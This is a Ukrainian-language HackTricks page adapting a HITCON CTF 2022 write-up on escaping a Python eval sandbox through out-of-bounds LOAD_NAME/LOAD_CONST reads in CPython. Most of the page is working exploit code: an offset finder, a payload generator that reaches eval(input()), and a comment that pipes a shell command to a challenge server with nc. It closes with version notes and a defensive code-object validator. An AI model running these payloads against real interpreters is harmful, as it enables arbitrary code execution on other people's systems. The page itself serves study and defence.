# <span class="translation-source-anchor" id="load_name--load_const-opcode-oob-read"></span>OOB-читання опкодів LOAD_NAME / LOAD_CONST

{{#include ../../../banners/hacktricks-training.md}}

Ця сторінка адаптує оригінальний розбір експлойту Splitline для HITCON CTF 2022 «V O I D».<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="tldr"></span>Коротко <a href="#tldr-2" id="tldr-2"></a>

Операнд `LOAD_NAME` або `LOAD_CONST` може читати за межами навмисно вкороченого кортежу `co_names` або `co_consts`. У цьому завданні до потрібного місця додають недосяжні фіктивні імена, доки сусідній елемент не міститиме корисний атрибут, наприклад `__getattribute__`.<sup>[[1]](#references)</sup>

Решта корисного навантаження повторно використовує відновлене ім’я для обходу пісочниці.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="overview"></span>Огляд <a href="#overview-1" id="overview-1"></a>

Обгортка завдання коротка: вона компілює один вираз, а потім обчислює його:<sup>[[1]](#references)</sup>

```python
source = input('>>> ')
if len(source) > 13337: exit(print(f"{'L':O<13337}NG"))
code = compile(source, '∅', 'eval').replace(co_consts=(), co_names=())
print(eval(code, {'__builtins__': {}}))
```

Вхідні дані компілюються в об’єкт коду Python, після чого обгортка замінює його `co_consts` і `co_names` порожніми кортежами перед викликом `eval`.<sup>[[1]](#references)[[5]](#references)</sup>

Будь-яка згенерована інструкція, яка й далі індексує одну з цих таблиць, може спричинити аварійне завершення інтерпретатора або відкрити вказівник на сусідній об’єкт — залежно від збірки.<sup>[[1]](#references)</sup>

### Читання за межами <a href="#out-of-bound-read" id="out-of-bound-read"></a>

Як виникає помилка сегментації?

Для виразу зі списком, наприклад `[a, b, c]`, компілятор генерує інструкції `LOAD_NAME` з послідовними операндами:<sup>[[1]](#references)[[2]](#references)</sup>

```
  1           0 LOAD_NAME                0 (a)
              2 LOAD_NAME                1 (b)
              4 LOAD_NAME                2 (c)
              6 BUILD_LIST               3
              8 RETURN_VALUE
```

Якщо `co_names` замінити на `()`, байткод і далі міститиме `LOAD_NAME 2`; отже, неперевірений доступ до кортежу може отримати вказівник за його межами замість того, щоб викликати `IndexError`.<sup>[[1]](#references)[[3]](#references)</sup>

Тут основними примітивами є `LOAD_NAME` і `LOAD_CONST`: їхні цілочисельні операнди вибирають елементи відповідно з `co_names` і `co_consts`.<sup>[[1]](#references)[[2]](#references)</sup>

У диспетчеризації CPython `LOAD_CONST` отримує вибраний елемент кортежу та поміщає його в стек; у релізних збірках використовується неперевірений засіб доступу до кортежу:<sup>[[3]](#references)</sup>

```c
case TARGET(LOAD_CONST): {
    PREDICTED(LOAD_CONST);
    PyObject *value = GETITEM(consts, oparg);
    Py_INCREF(value);
    PUSH(value);
    FAST_DISPATCH();
}
```

Перевіряйте зростаючі операнди `LOAD_NAME` у цільовому інтерпретаторі, щоб знайти корисні елементи. У середовищі завдання Splitline виявив корисні зсуви понад 700, але розташування залежить від збірки; налагоджувач допоможе дослідити сусідню пам’ять.<sup>[[1]](#references)</sup>

### Створення експлойту <a href="#generating-the-exploit" id="generating-the-exploit"></a>

Коли знайдеться зсув, що дає корисне ім’я, розмістіть читання поза межами в недосяжному виразі, а той самий елемент `co_names` використайте в доступі до атрибута у досяжній гілці.<sup>[[1]](#references)</sup>

Наприклад, якщо зсув 5 дає `__getattribute__`, залиште це ім’я в елементі 5, а корисний пошук виконайте в гілці з хибною умовою:<sup>[[1]](#references)</sup>

```python
[a,b,c,d,e,__getattribute__] if [] else [
    [].__getattribute__
    # you can get the __getattribute__ method of list object now!
]
```

> Відновлений текст не обов’язково має бути `__getattribute__`; у цьому елементі можна розмістити будь-який ідентифікатор, потрібний для корисного навантаження.<sup>[[1]](#references)</sup>

Як показує дизасемблювання, компілятор повторно використовує елемент `co_names` для кожного повторного входження того самого імені:<sup>[[1]](#references)[[2]](#references)</sup>

```python
              0 BUILD_LIST               0
              2 POP_JUMP_IF_FALSE       20
        >>    4 LOAD_NAME                0 (a)
        >>    6 LOAD_NAME                1 (b)
        >>    8 LOAD_NAME                2 (c)
        >>   10 LOAD_NAME                3 (d)
        >>   12 LOAD_NAME                4 (e)
        >>   14 LOAD_NAME                5 (__getattribute__)
             16 BUILD_LIST               6
             18 RETURN_VALUE
             20 BUILD_LIST               0
        >>   22 LOAD_ATTR                5 (__getattribute__)
             24 BUILD_LIST               1
             26 RETURN_VALUE
```

Оскільки `LOAD_ATTR` також отримує ім’я через `co_names`, у досяжній гілці можна повторно використати цей елемент; про упаковані операнди в новіших версіях CPython ідеться в примітках щодо версій нижче.<sup>[[1]](#references)[[2]](#references)</sup>

Невеликі невід’ємні цілі числа можна отримати за допомогою булевих виразів без констант:<sup>[[1]](#references)</sup>

- 0: не \[\[]]
- 1: ні \[]
- 2: (ні \[]) + (ні \[])
- ...

### <span class="translation-source-anchor" id="exploit-script"></span>Скрипт експлойту <a href="#exploit-script-1" id="exploit-script-1"></a>

В оригінальному експлойті використовувалися імена, а не константи, щоб не перевищити обмеження довжини для завдання.<sup>[[1]](#references)</sup>

Цей допоміжний код перебирає зміщення можливих імен, створюючи об’єкт коду з порожнім кортежем `co_names`.<sup>[[1]](#references)</sup>

```python
from types import CodeType
from opcode import opmap
from sys import argv


class MockBuiltins(dict):
    def __getitem__(self, k):
        if type(k) == str:
            return k


if __name__ == '__main__':
    n = int(argv[1])

    code = [
        *([opmap['EXTENDED_ARG'], n // 256]
          if n // 256 != 0 else []),
        opmap['LOAD_NAME'], n % 256,
        opmap['RETURN_VALUE'], 0
    ]

    c = CodeType(
        0, 0, 0, 0, 0, 0,
        bytes(code),
        (), (), (), '<sandbox>', '<eval>', 0, b'', ()
    )

    ret = eval(c, {'__builtins__': MockBuiltins()})
    if ret:
        print(f'{n}: {ret}')

# for i in $(seq 0 10000); do python find.py $i ; done
```

Наведений нижче генератор зіставляє відновлені зміщення з іменами та формує корисне навантаження на рівні вихідного коду.<sup>[[1]](#references)</sup>

```python
import sys
import unicodedata


class Generator:
    # get numner
    def __call__(self, num):
        if num == 0:
            return '(not[[]])'
        return '(' + ('(not[])+' * num)[:-1] + ')'

    # get string
    def __getattribute__(self, name):
        try:
            offset = None.__dir__().index(name)
            return f'keys[{self(offset)}]'
        except ValueError:
            offset = None.__class__.__dir__(None.__class__).index(name)
            return f'keys2[{self(offset)}]'


_ = Generator()

names = []
chr_code = 0
for x in range(4700):
    while True:
        chr_code += 1
        char = unicodedata.normalize('NFKC', chr(chr_code))
        if char.isidentifier() and char not in names:
            names.append(char)
            break

offsets = {
    "__delitem__": 2800,
    "__getattribute__": 2850,
    '__dir__': 4693,
    '__repr__': 2128,
}

variables = ('keys', 'keys2', 'None_', 'NoneType',
             'm_repr', 'globals', 'builtins',)

for name, offset in offsets.items():
    names[offset] = name

for i, var in enumerate(variables):
    assert var not in offsets
    names[792 + i] = var


source = f'''[
({",".join(names)}) if [] else [],
None_ := [[]].__delitem__({_(0)}),
keys := None_.__dir__(),
NoneType := None_.__getattribute__({_.__class__}),
keys2 := NoneType.__dir__(NoneType),
get := NoneType.__getattribute__,
m_repr := get(
    get(get([],{_.__class__}),{_.__base__}),
    {_.__subclasses__}
)()[-{_(2)}].__repr__,
globals := get(m_repr, m_repr.__dir__()[{_(6)}]),
builtins := globals[[*globals][{_(7)}]],
builtins[[*builtins][{_(19)}]](
    builtins[[*builtins][{_(28)}]](), builtins
)
]'''.strip().replace('\n', '').replace(' ', '')

print(f"{len(source) = }", file=sys.stderr)
print(source)

# (python exp.py; echo '__import__("os").system("sh")'; cat -) | nc challenge.server port
12345678910111213141516171819202122232425262728293031323334353637383940414243444546474849505152535455565758596061626364656667686970717273
```

На високому рівні згенероване корисне навантаження отримує глобальні змінні функції, відновлює `builtins` і викликає `eval(input())`.<sup>[[1]](#references)</sup>

```python
getattr = (None).__getattribute__('__class__').__getattribute__
builtins = getattr(
  getattr(
    getattr(
      [].__getattribute__('__class__'),
    '__base__'),
  '__subclasses__'
  )()[-2],
'__repr__').__getattribute__('__globals__')['builtins']
builtins['eval'](builtins['input']())
```

---

### <span class="translation-source-anchor" id="version-notes-and-affected-opcodes-python-311313"></span>Примітки щодо версій і вразливих опкодів (Python 3.11–3.13)

- У CPython 3.11–3.13 інструкції й далі використовують цілі операнди для індексації таблиць констант та імен об’єкта коду. Якщо будь-який із кортежів коротший за індекс, на який посилаються, неперевірений доступ може прочитати вказівник на сусідній об’єкт і спричинити збій або виконати над ним операцію; точна поведінка залежить від збірки інтерпретатора.<sup>[[2]](#references)[[3]](#references)</sup>
  - `LOAD_CONST consti` і (починаючи з 3.12) `RETURN_CONST consti` читають `co_consts[consti]`.<sup>[[2]](#references)</sup>
  - До інструкцій, що безпосередньо використовують таблицю імен, належать `LOAD_NAME`, `STORE_NAME`, `DELETE_NAME`, `STORE_GLOBAL`, `DELETE_GLOBAL`, `IMPORT_NAME`, `IMPORT_FROM`, `STORE_ATTR`, `DELETE_ATTR`, а також (починаючи з 3.12) `LOAD_FROM_DICT_OR_GLOBALS`.<sup>[[2]](#references)</sup>
  - `LOAD_GLOBAL namei` і `LOAD_ATTR namei` використовують `co_names[namei >> 1]`; молодший біт керує задокументованою поведінкою NULL/методу. (Починаючи з 3.12) `LOAD_SUPER_ATTR namei` використовує `co_names[namei >> 2]` і пакує два прапорці в молодші біти.<sup>[[2]](#references)</sup>
- У Python 3.11+ з’явилися адаптивні/вбудовані кеші, які додають приховані записи `CACHE` між інструкціями. Під час створення `co_code` у байткоді, написаному вручну, потрібно враховувати ці записи.<sup>[[2]](#references)</sup>

Практичний висновок: розташування байткоду та відновлені зміщення залежать від випуску й збірки. Перш ніж покладатися на цю техніку та будь-яке згенероване корисне навантаження, перевірте їх на цільовій версії CPython.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="quick-scanner-for-useful-oob-indexes-311312-compatible"></span>Швидкий сканер корисних індексів поза межами масиву (сумісний із 3.11+/3.12+)

Якщо ви хочете шукати цікаві об’єкти безпосередньо в байткоді, а не у високорівневому вихідному коді, можна генерувати мінімальні об’єкти коду й перебирати індекси. Наведений нижче допоміжний код вставляє вбудовані кеші згідно з метаданими `dis` цільового інтерпретатора.<sup>[[2]](#references)</sup>

```python
import dis, types

def assemble(ops):
    # ops: list of (opname, arg) pairs
    cache = bytes([dis.opmap.get("CACHE", 0), 0])
    out = bytearray()
    for op, arg in ops:
        opc = dis.opmap[op]
        out += bytes([opc, arg])
        # Python >=3.11 inserts per-opcode inline cache entries
        ncache = getattr(dis, "_inline_cache_entries", {}).get(opc, 0)
        out += cache * ncache
    return bytes(out)

# Reuse an existing function's code layout to simplify CodeType construction
base = (lambda: None).__code__

# Example: probe co_consts[i] with LOAD_CONST i and return it
# co_consts/co_names are intentionally empty so LOAD_* goes OOB

def probe_const(i):
    code = assemble([
        ("RESUME", 0),          # 3.11+
        ("LOAD_CONST", i),
        ("RETURN_VALUE", 0),
    ])
    c = base.replace(co_code=code, co_consts=(), co_names=())
    try:
        return eval(c)
    except Exception:
        return None

for idx in range(0, 300):
    obj = probe_const(idx)
    if obj is not None:
        print(idx, type(obj), repr(obj)[:80])
```

Примітки
- Щоб перевірити імена, замініть `LOAD_CONST` на `LOAD_NAME`/`LOAD_GLOBAL`/`LOAD_ATTR` і скоригуйте використання стека та упакований операнд відповідно до цільового опкоду.<sup>[[2]](#references)</sup>
- За потреби використовуйте `EXTENDED_ARG` або кілька байтів `arg`, щоб дістатися індексів >255. Цей допоміжний код виводить лише молодший байт операнда, тому для більших індексів потрібна побудова необроблених байтів або кілька завантажень.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="minimal-bytecode-only-rce-pattern-co_consts-oob--builtins--evalinput"></span>Мінімальний шаблон RCE лише на байткоді (co_consts поза межами → builtins → eval/input)

Щойно ви визначите індекс `co_consts`, який відповідає модулю builtins, можна відтворити `eval(input())` без `co_names`, маніпулюючи стеком. У матеріалах B01lers CTF 2024 `awpcode` описано той самий шаблон читання поза межами масиву.<sup>[[4]](#references)</sup>

```python
# Build co_code that:
# 1) LOAD_CONST <builtins_idx> → push builtins module
# 2) Use stack shuffles and BUILD_TUPLE/UNPACK_EX to peel strings like 'input'/'eval'
#    out of objects living nearby in memory (e.g., from method tables),
# 3) BINARY_SUBSCR to do builtins["input"] / builtins["eval"], CALL each, and RETURN_VALUE
# This pattern is the same idea as the high-level exploit above, but expressed in raw bytecode.
```

Такий підхід лише зі стеком корисний, коли завдання дає змогу безпосередньо керувати `co_code`, але вимагає, щоб `co_consts=()` і `co_names=()`; він дає змогу уникнути хитрощів на рівні вихідного коду й зменшити розмір корисного навантаження завдяки стековим операціям байткоду та конструкторам кортежів.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="defensive-checks-and-mitigations-for-sandboxes"></span>Захисні перевірки та заходи пом’якшення ризиків для пісочниць

Якщо ви створюєте пісочницю Python, яка компілює або виконує недовірений код, не покладайтеся на те, що CPython перевірить межі індексів кортежів, які використовуються байткодом. Перевіряйте об’єкти коду перед виконанням.<sup>[[2]](#references)[[3]](#references)</sup>

Практичний валідатор (відхиляє доступ поза межами до co_consts/co_names).<sup>[[2]](#references)</sup>

```python
import dis

def max_name_index(code):
    max_idx = -1
    direct_name_ops = {
        "LOAD_NAME", "STORE_NAME", "DELETE_NAME", "STORE_GLOBAL", "DELETE_GLOBAL",
        "IMPORT_NAME", "IMPORT_FROM", "STORE_ATTR", "DELETE_ATTR",
        "LOAD_FROM_DICT_OR_GLOBALS",
    }
    for ins in dis.get_instructions(code):
        if ins.opname in direct_name_ops | {"LOAD_ATTR", "LOAD_GLOBAL", "LOAD_SUPER_ATTR"}:
            namei = ins.arg or 0
            # 3.11+: LOAD_ATTR/LOAD_GLOBAL pack one flag; LOAD_SUPER_ATTR packs two.
            if ins.opname in {"LOAD_ATTR", "LOAD_GLOBAL"}:
                namei >>= 1
            elif ins.opname == "LOAD_SUPER_ATTR":
                namei >>= 2
            max_idx = max(max_idx, namei)
    return max_idx

def max_const_index(code):
    return max([ins.arg for ins in dis.get_instructions(code)
                if ins.opname in {"LOAD_CONST", "RETURN_CONST"}] + [-1])

def validate_code_object(code: type((lambda:0).__code__)):
    if max_const_index(code) >= len(code.co_consts):
        raise ValueError("Bytecode refers to const index beyond co_consts length")
    if max_name_index(code) >= len(code.co_names):
        raise ValueError("Bytecode refers to name index beyond co_names length")

# Example use in a sandbox:
# src = input(); c = compile(src, '<sandbox>', 'exec')
# c = c.replace(co_consts=(), co_names=())       # if you really need this, validate first
# validate_code_object(c)
# eval(c, {'__builtins__': {}})
```

Додаткові способи пом’якшення ризиків
- Не дозволяйте застосовувати довільний `CodeType.replace(...)` до недовірених даних або виконуйте суворі структурні перевірки отриманого об’єкта коду.
- Розгляньте можливість запускати недовірений код в окремому процесі з ізоляцією на рівні ОС (seccomp, об’єкти завдань, контейнери), а не покладатися на семантику CPython.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Опис розв’язання Splitline для HITCON CTF 2022 «V O I D» (джерело цієї техніки та загальний ланцюжок експлуатації)](https://blog.splitline.tw/hitcon-ctf-2022/)
- [2] [Документація Python 3.13 для `dis` (індекси байткоду, упаковані операнди імен і вбудовані кеші)](https://docs.python.org/3.13/library/dis.html)
- [3] [Макроси доступу до кортежів CPython 3.13.5 (`GETITEM`)](https://github.com/python/cpython/blob/v3.13.5/Python/ceval_macros.h#L133-L143)
- [4] [Опис розв’язання завдання `awpcode` на B01lers CTF 2024 (CygnusX)](https://github.com/b01lers/b01lers-ctf-2024-public/tree/main/misc/awpcode)
- [5] [Python C API: об’єкти коду](https://docs.python.org/3/c-api/code.html)

{{#include ../../../banners/hacktricks-training.md}}
